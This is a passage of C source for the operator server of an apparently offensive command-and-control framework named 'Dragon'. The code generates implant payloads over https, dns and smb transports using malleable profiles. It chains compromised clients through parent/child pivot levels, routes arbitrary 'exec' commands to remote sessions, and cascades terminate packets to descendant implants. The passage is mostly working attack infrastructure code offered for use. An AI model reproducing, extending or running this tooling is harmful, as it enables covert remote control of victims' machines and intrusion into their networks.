            if (!father_id[0]) {
                cmd_printf("Usage: generate smb <level> <father_ip> <father_id> <listener_name>\n");
            } else {
                profile_reload();
                malleable_profile_t prof = g_profile;
                int found_father = 0;
                pthread_mutex_lock(&clients_collection_mutex);
                for (int i = 0; i < MAX_CLIENTS; i++) {
                    if (clients[i] && clients[i]->id &&
                        strcmp(clients[i]->id, father_id) == 0) {
                        RemoteListener *rl = clients[i]->remote_listeners;
                        while (rl) {
                            if (strcmp(rl->name, listener_name) == 0) {
                                prof = rl->profile;
                                cmd_printf("[GENERATE] using listener profile \"%s\" from %s\n",
                                       listener_name, father_id);
                                found_father = 1;
                                break;
                            }
                            rl = rl->next;
                        }
                        if (!found_father && clients[i]->profile_received) {
                            prof = clients[i]->profile;
                            cmd_printf("[WARN] no listener \"%s\" for %s, fallback to 0x50 profile\n",
                                   listener_name, father_id);
                            found_father = 1;
                        }
                        break;
                    }
                }
                pthread_mutex_unlock(&clients_collection_mutex);
                if (!found_father)
                    cmd_printf("[WARN] father %s not found, using current profile\n",
                           father_id);

                if (strcmp(transport, "dns") == 0 &&
                    (prof.dns_domain[0] == '\0' ||
                     strcmp(prof.dns_domain, "c2.example.com") == 0))
                    cmd_printf("[WARN] DNS domain not set in %s\n", PROFILE_CONF_PATH);

                profile_dump(&prof);
                generate_client(transport, level, "0.0.0.0", 0, ip, port, listener_name, &prof);
                char ev[256];
                snprintf(ev, sizeof(ev), "payload_generated:%s:level=%d:%s:%d", transport, level, ip, port);
                ctrl_push_event(ev);
            }

        } else if (n < 4) {
            cmd_printf("Usage:\n");
            cmd_printf("  generate <transport> <level> <ip> <port> <listener_name>\n");
            cmd_printf("  generate <transport> <level> <father_ip> <father_port> <father_id> <listener_name>\n");
            cmd_printf("  generate smb <level> <father_ip> <father_id> <listener_name>\n");
            cmd_printf("Examples:\n");
            cmd_printf("  generate https 1 192.168.1.100 8080\n");
            cmd_printf("  generate https 2 192.168.1.50 4447 father_id\n");
            cmd_printf("  generate smb 2 192.168.1.50 father_id\n");
            cmd_printf("\nProfile loaded from %s (edit before generate)\n", PROFILE_CONF_PATH);

        } else {
            profile_reload();
            malleable_profile_t prof = g_profile;

            if (level == 1) {
                ListeningSocket *found = NULL;
                pthread_mutex_lock(&list_mutex);
                ListeningSocket *ls = head_listeners;
                while (ls) {
                    if (strcmp(ls->name, listener_name) == 0 && ls->active) {
                        found = ls;
                        break;
                    }
                    ls = ls->next;
                }
                pthread_mutex_unlock(&list_mutex);
                if (found) {
                    prof = found->profile;
                    cmd_printf("[GENERATE] using profile from listener \"%s\"\n", listener_name);
                } else
                    cmd_printf("[WARN] no active listener \"%s\", using current profile\n",
                           listener_name);
            } else {
                if (father_id[0]) {
                    int found_father = 0;
                    pthread_mutex_lock(&clients_collection_mutex);
                    for (int i = 0; i < MAX_CLIENTS; i++) {
                        if (clients[i] && clients[i]->id &&
                            strcmp(clients[i]->id, father_id) == 0) {
                            RemoteListener *rl = clients[i]->remote_listeners;
                            while (rl) {
                                if (strcmp(rl->name, listener_name) == 0) {
                                    prof = rl->profile;
                                    cmd_printf("[GENERATE] using listener profile \"%s\" from %s\n",
                                           listener_name, father_id);
                                    found_father = 1;
                                    break;
                                }
                                rl = rl->next;
                            }
                            if (!found_father && clients[i]->profile_received) {
                                prof = clients[i]->profile;
                                cmd_printf("[WARN] no listener \"%s\" for %s, fallback to 0x50 profile\n",
                                       listener_name, father_id);
                                found_father = 1;
                            }
                            break;
                        }
                    }
                    pthread_mutex_unlock(&clients_collection_mutex);
                    if (!found_father)
                        cmd_printf("[WARN] father %s not found, using current profile\n",
                               father_id);
                } else
                    cmd_printf("[WARN] no father_id given for L%d, using current profile\n",
                           level);
            }

            if (strcmp(transport, "dns") == 0 &&
                (prof.dns_domain[0] == '\0' ||
                 strcmp(prof.dns_domain, "c2.example.com") == 0))
                cmd_printf("[WARN] DNS domain not set in %s\n", PROFILE_CONF_PATH);

            profile_dump(&prof);

            if (level == 1)
                generate_client(transport, level, ip, port, "0.0.0.0", 0, listener_name, &prof);
            else
                generate_client(transport, level, "0.0.0.0", 0, ip, port, listener_name, &prof);
            char ev[256];
            snprintf(ev, sizeof(ev), "payload_generated:%s:level=%d:%s:%d", transport, level, ip, port);
            ctrl_push_event(ev);
        }
    } else if (strcmp(command, "profile_init") == 0) {
        profile_save_default(PROFILE_CONF_PATH);

    } else if (strcmp(command, "profile_reload") == 0) {
        profile_reload();
        if (g_profile_loaded)
            profile_dump(&g_profile);

    } else if (strcmp(command, "profile") == 0) {
        if (g_profile_loaded)
            profile_dump(&g_profile);
        else
            cmd_printf("[PROFILE] not loaded. Run 'profile init' to create it.\n");
    } else if (strcmp(command, "listeners") == 0) {
            registry_list_all();
    } else if (strncmp(command, "exit", 4) == 0) {
        /* exit is handled by the interactive loop, not here */
        cmd_printf("Use the interactive terminal to exit.\n");

    } else if (strncmp(command, "exec ", 5) == 0) {
        /* exec <id> <command>
         * Finds the client by ID, resolves the listener port
         * automatically, and sends the command. Used by the
         * teamserver so it does not need to know port/level. */
        char target_id[ID_LEN] = {0};
        char *rest = (char *)command + 5;
        while (*rest == ' ') rest++;
        int ei = 0;
        while (ei < ID_LEN-1 && *rest && *rest != ' ')
            target_id[ei++] = *rest++;
        target_id[ei] = '\0';
        while (*rest == ' ') rest++;

        if (!*rest || !target_id[0]) {
            cmd_printf("Usage: exec <id> <command>\n");
        } else {
            CLIENT *target = return_client_by_id(target_id);
            if (!target) {
                cmd_printf("[ERROR] Client %s not found\n", target_id);
            } else {
                int level = target->level;
                /* walk up the father chain to find the level-1 hop */
                CLIENT *hop = target;
                while (hop && hop->level > 1)
                    hop = return_client_by_id(hop->father);

                if (!hop) {
                    cmd_printf("[ERROR] Cannot find route to %s\n", target_id);
                } else {
                    /* find the listener port for this hop */
                    int port = 0;
                    pthread_mutex_lock(&list_mutex);
                    ListeningSocket *ls = head_listeners;
                    while (ls) {
                        if (ls->occupied && ls->client == hop) {
                            port = ls->port;
                            break;
                        }
                        ls = ls->next;
                    }
                    pthread_mutex_unlock(&list_mutex);

                    if (port)
                        send_command_to_client(port, level, target_id, rest);
                    else
                        cmd_printf("[ERROR] No active listener for client\n");
                }
            }
        }

    } else if (strncmp(command, "disconnect_client ", 18) == 0) {
        /* disconnect_client <id>
         * Sends 0x04 (DISCONNECT) to the client and all its descendants.
         * Descendants are signalled FIRST (deepest level first) while
         * the routing path is still alive, then the target itself. */
        const char *dc_id = command + 18;
        while (*dc_id == ' ') dc_id++;
        if (!*dc_id) {
            cmd_printf("Usage: disconnect_client <id>\n");
        } else {
            CLIENT *target = return_client_by_id(dc_id);
            if (!target) {
                cmd_printf("[ERROR] Client %s not found\n", dc_id);
            } else if (target->conn && target->trans) {
                /* resolve L1 nexthop for routing */
                CLIENT *nexthop = target;
                if (target->level > 1) {
                    CLIENT *hop = target;
                    while (hop && hop->level > 1)
                        hop = return_client_by_id(hop->father);
                    if (hop) nexthop = hop;
                }

                /* --- Phase 1: collect all descendants --- */
                /* Temporary array of descendant indices */
                int desc_idx[MAX_CLIENTS];
                int desc_count = 0;

                pthread_mutex_lock(&clients_collection_mutex);
                /* Mark target with a temp flag to seed the scan.
                 * We use a simple visited array approach. */
                int is_desc[MAX_CLIENTS];
                memset(is_desc, 0, sizeof(is_desc));

                /* find target index */
                int target_idx = -1;
                for (int i = 0; i < MAX_CLIENTS; ++i) {
                    if (clients[i] && clients[i]->id &&
                        strcmp(clients[i]->id, dc_id) == 0 &&
                        strcmp(clients[i]->status, "active") == 0) {
                        target_idx = i;
                        is_desc[i] = 1;  /* seed */
                        break;
                    }
                }

                /* cascade: find all descendants */
                if (target_idx >= 0) {
                    int found_new = 1;
                    while (found_new) {
                        found_new = 0;
                        for (int i = 0; i < MAX_CLIENTS; ++i) {
                            if (!clients[i] || !clients[i]->id) continue;
                            if (is_desc[i]) continue;  /* already found */
                            if (strcmp(clients[i]->status, "active") != 0) continue;
                            /* is this client's father in the desc set? */
                            for (int j = 0; j < MAX_CLIENTS; ++j) {
                                if (!is_desc[j] || !clients[j] || !clients[j]->id) continue;
                                if (strcmp(clients[i]->father, clients[j]->id) == 0) {
                                    is_desc[i] = 1;
                                    desc_idx[desc_count++] = i;
                                    found_new = 1;
                                    break;
                                }
                            }
                        }
                    }
                }
                pthread_mutex_unlock(&clients_collection_mutex);

                /* --- Phase 2: send 0x04 to descendants (deepest first) --- */
                /* Sort by level descending so deepest children terminate first
                 * while routing path through their parents is still alive */
                for (int a = 0; a < desc_count - 1; ++a) {
                    for (int b = a + 1; b < desc_count; ++b) {
                        if (clients[desc_idx[a]]->level < clients[desc_idx[b]]->level) {
                            int tmp = desc_idx[a];
                            desc_idx[a] = desc_idx[b];
                            desc_idx[b] = tmp;
                        }
                    }
                }
                for (int d = 0; d < desc_count; ++d) {
                    CLIENT *desc = clients[desc_idx[d]];
                    if (desc && desc->id) {
                        cmd_printf("[DISCONNECT] Sending terminate to descendant %s (L%d)\n",
                                   desc->id, desc->level);
                        file_send_packet(nexthop, (desc->level > 1) ? desc : NULL,
                                         desc->level, desc->id, "0x04", "", 0);
                    }
                }

                /* --- Phase 3: send 0x04 to the target itself --- */
                cmd_printf("[DISCONNECT] Sending terminate to %s\n", dc_id);
                file_send_packet(nexthop, (target->level > 1) ? target : NULL,
                                 target->level, dc_id, "0x04", "", 0);

                /* --- Phase 4: mark all dead + push events --- */
                pthread_mutex_lock(&clients_collection_mutex);
                if (target_idx >= 0 && clients[target_idx]) {
                    cmd_printf("[DISCONNECT] Target %s marked dead\n", dc_id);
                    registry_remove_all_for_client(target_idx);
                    clients[target_idx]->status = "dead";
                    if (clients[target_idx]->level > 1) clients[target_idx]->conn = NULL;
                    char ev0[256];
                    snprintf(ev0, sizeof(ev0), "session_lost:%s", dc_id);
                    ctrl_push_event(ev0);
                }
                for (int d = 0; d < desc_count; ++d) {
                    int idx = desc_idx[d];
                    if (clients[idx]) {
                        cmd_printf("[DISCONNECT] Descendant %s marked dead\n",
                                   clients[idx]->id);
                        registry_remove_all_for_client(idx);
                        clients[idx]->status = "dead";
                        if (clients[idx]->level > 1) clients[idx]->conn = NULL;
                        char ev2[256];
                        snprintf(ev2, sizeof(ev2), "session_lost:%s", clients[idx]->id);
                        ctrl_push_event(ev2);
                    }
                }
                pthread_mutex_unlock(&clients_collection_mutex);
            } else {
                cmd_printf("[DISCONNECT] Client %s has no active connection\n", dc_id);
            }
        }

    } else if (strncmp(command, "remove_client ", 14) == 0) {
        /* remove_client <id>
         * Send 0x04 to the client and all descendants (so processes
         * actually terminate), then remove them from the client list. */
        const char *rm_id = command + 14;
        while (*rm_id == ' ') rm_id++;
        if (!*rm_id) {
            cmd_printf("Usage: remove_client <id>\n");
        } else {
            CLIENT *rm_target = return_client_by_id(rm_id);

            /* --- Send 0x04 to target + descendants if still connected --- */
            if (rm_target && rm_target->conn && rm_target->trans) {
                CLIENT *rm_nexthop = rm_target;
                if (rm_target->level > 1) {
                    CLIENT *hop = rm_target;
                    while (hop && hop->level > 1)
                        hop = return_client_by_id(hop->father);
                    if (hop) rm_nexthop = hop;
                }

                /* collect descendants */
                int rm_desc[MAX_CLIENTS];
                int rm_desc_count = 0;
                int rm_is_desc[MAX_CLIENTS];
                memset(rm_is_desc, 0, sizeof(rm_is_desc));

                pthread_mutex_lock(&clients_collection_mutex);
                int rm_target_idx = -1;
                for (int i = 0; i < MAX_CLIENTS; ++i) {
                    if (clients[i] && clients[i]->id &&
                        strcmp(clients[i]->id, rm_id) == 0 &&
                        strcmp(clients[i]->status, "active") == 0) {
                        rm_target_idx = i;
                        rm_is_desc[i] = 1;
                        break;
                    }
                }
                if (rm_target_idx >= 0) {
                    int found_new = 1;
                    while (found_new) {
                        found_new = 0;
                        for (int i = 0; i < MAX_CLIENTS; ++i) {
                            if (!clients[i] || !clients[i]->id || rm_is_desc[i]) continue;
                            if (strcmp(clients[i]->status, "active") != 0) continue;
                            for (int j = 0; j < MAX_CLIENTS; ++j) {
                                if (!rm_is_desc[j] || !clients[j] || !clients[j]->id) continue;
                                if (strcmp(clients[i]->father, clients[j]->id) == 0) {
                                    rm_is_desc[i] = 1;
                                    rm_desc[rm_desc_count++] = i;
                                    found_new = 1;
                                    break;
                                }
                            }
                        }
                    }
                }
                pthread_mutex_unlock(&clients_collection_mutex);

                /* send 0x04 deepest first */
                for (int a = 0; a < rm_desc_count - 1; ++a) {
                    for (int b = a + 1; b < rm_desc_count; ++b) {
                        if (clients[rm_desc[a]]->level < clients[rm_desc[b]]->level) {
                            int tmp = rm_desc[a]; rm_desc[a] = rm_desc[b]; rm_desc[b] = tmp;
                        }
                    }
                }
                for (int d = 0; d < rm_desc_count; ++d) {
                    CLIENT *desc = clients[rm_desc[d]];
                    if (desc && desc->id) {
                        cmd_printf("[REMOVE] Sending terminate to descendant %s\n", desc->id);
                        file_send_packet(rm_nexthop, (desc->level > 1) ? desc : NULL,
                                         desc->level, desc->id, "0x04", "", 0);
                    }
                }
                cmd_printf("[REMOVE] Sending terminate to %s\n", rm_id);
                file_send_packet(rm_nexthop, (rm_target->level > 1) ? rm_target : NULL,
                                 rm_target->level, rm_id, "0x04", "", 0);
            }

            /* --- Now remove from client list --- */
            int found = 0;
            pthread_mutex_lock(&clients_collection_mutex);

            /* Mark target dead to seed cascade scan */
            for (int i = 0; i < MAX_CLIENTS; ++i) {
                if (clients[i] && clients[i]->id &&
                    strcmp(clients[i]->id, rm_id) == 0) {
                    clients[i]->status = "dead";
                    break;
                }
            }
            /* cascade: remove descendants */
            {
                int found_desc = 1;
                while (found_desc) {
                    found_desc = 0;
                    for (int i = 0; i < MAX_CLIENTS; ++i) {
                        if (!clients[i] || !clients[i]->id) continue;
                        if (strcmp(clients[i]->status, "active") != 0) continue;
                        int parent_dead = 0;
                        for (int j = 0; j < MAX_CLIENTS; ++j) {
                            if (!clients[j] || !clients[j]->id) continue;
                            if (strcmp(clients[j]->status, "active") == 0) continue;
                            if (strcmp(clients[i]->father, clients[j]->id) == 0) {
                                parent_dead = 1;
                                break;
                            }
                        }
                        if (!parent_dead) continue;
                        cmd_printf("[REMOVE] Descendant %s removed\n", clients[i]->id);
                        registry_remove_all_for_client(i);
                        clients[i]->conn = NULL;
                        clients[i]->status = "dead";
                        char ev_child[256];
                        snprintf(ev_child, sizeof(ev_child), "session_removed:%s",
                                 clients[i]->id);
                        ctrl_push_event(ev_child);
                        free_dead_client_slot(clients[i]);
                        clients[i] = NULL;
                        found_desc = 1;
                    }
                }
            }

            /* remove the target */
            for (int i = 0; i < MAX_CLIENTS; ++i) {
                if (clients[i] && clients[i]->id &&
                    strcmp(clients[i]->id, rm_id) == 0) {
                    cmd_printf("[REMOVE] Removing client %s\n", rm_id);
                    registry_remove_all_for_client(i);
                    if (clients[i]->level <= 1 &&
                        clients[i]->conn && clients[i]->trans) {
                        clients[i]->trans->close(clients[i]->conn);
                    }
                    clients[i]->conn = NULL;
                    clients[i]->status = "dead";
                    free_dead_client_slot(clients[i]);
                    clients[i] = NULL;
                    found = 1;
                    break;
                }
            }
            pthread_mutex_unlock(&clients_collection_mutex);

            if (!found) cmd_printf("[ERROR] Client %s not found\n", rm_id);
            else {
                char ev[256];
                snprintf(ev, sizeof(ev), "session_removed:%s", rm_id);
                ctrl_push_event(ev);
            }
        }

    } else if (strcmp(command, "help") == 0) {
        print_help_commands();

    } else {
        cmd_printf("Unknown command\n");
    }
}

/* =========================================================================
 * main
 *
 * Entry point. Inits libsodium, loads server key, connects to MongoDB,
 * starts control socket, runs the operator command loop via readline.
 * ====================================================================== */
int main(int argc, char const *argv[]) {
    /* check for --headless flag (used when Go team server spawns us) */
    int headless = 0;
    const char *sock_path = "/tmp/dragon.sock";
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--headless") == 0)
            headless = 1;
        else if (strcmp(argv[i], "--socket") == 0 && i + 1 < argc)
            sock_path = argv[++i];
    }

    if (set_mongodb_connection() != EXIT_SUCCESS) {
        fprintf(stderr, "Failed to connect to MongoDB\n");
        exit(EXIT_FAILURE);
    }
    if (sodium_init() < 0) {
        fprintf(stderr, "libsodium init failed\n");
        exit(EXIT_FAILURE);
    }
    load_server_key();

    pthread_t beacon_thread;
    pthread_create(&beacon_thread, NULL, check_inactive_client, NULL);
    pthread_detach(beacon_thread);

    profile_save_default(PROFILE_CONF_PATH);
    profile_reload();

    /* start the control socket so the team server can connect */
    if (ctrl_start(sock_path, handle_command) != 0) {
        fprintf(stderr, "Failed to start control socket on %s\n", sock_path);
        exit(EXIT_FAILURE);
    }
    printf("[CTRL] control socket listening on %s\n", sock_path);

    if (headless) {
        /* headless mode: no interactive prompt, just wait for signals */
        printf("[CTRL] running in headless mode (no interactive prompt)\n");
        fflush(stdout);
        sigset_t waitset;
        sigemptyset(&waitset);
        sigaddset(&waitset, SIGINT);
        sigaddset(&waitset, SIGTERM);
        sigprocmask(SIG_BLOCK, &waitset, NULL);
        int sig;
        sigwait(&waitset, &sig);
        printf("\n[CTRL] received signal %d, shutting down...\n", sig);
        ctrl_stop();
        destroy_db_connection();
        return 0;
    }

    /* interactive mode: normal readline prompt */
    char *input;
    char  command[2048];
    print_help_commands();

    while (1) {
        input = readline("\nDragon: ");
        if (input == NULL) { printf("\n"); break; }
        if (*input != '\0') add_history(input);

        strncpy(command, input, sizeof(command) - 1);
        command[sizeof(command)-1] = '\0';
        trim_newline(command);
        free(input);

        if (command[0] == '\0') continue;

        /* exit is the only command handled here, everything else
         * goes through handle_command which is shared with the
         * control socket. Lock the mutex so they never run at
         * the same time. */
        if (strncmp(command, "exit", 4) == 0) {
            pthread_mutex_lock(&list_mutex);
            while (head_listeners) {
                ListeningSocket *ls = head_listeners;
                head_listeners = ls->next;
                ls->active = 0;
                if (ls->trans && ls->trans->close_listener)
                    ls->trans->close_listener(ls->handle);
                /* ls is freed by its listener_thread on exit */
            }
            pthread_mutex_unlock(&list_mutex);
            printf("Exiting...\n");
            break;
        }

        handle_command(command);
    }

    ctrl_stop();
    destroy_db_connection();
    return 0;
}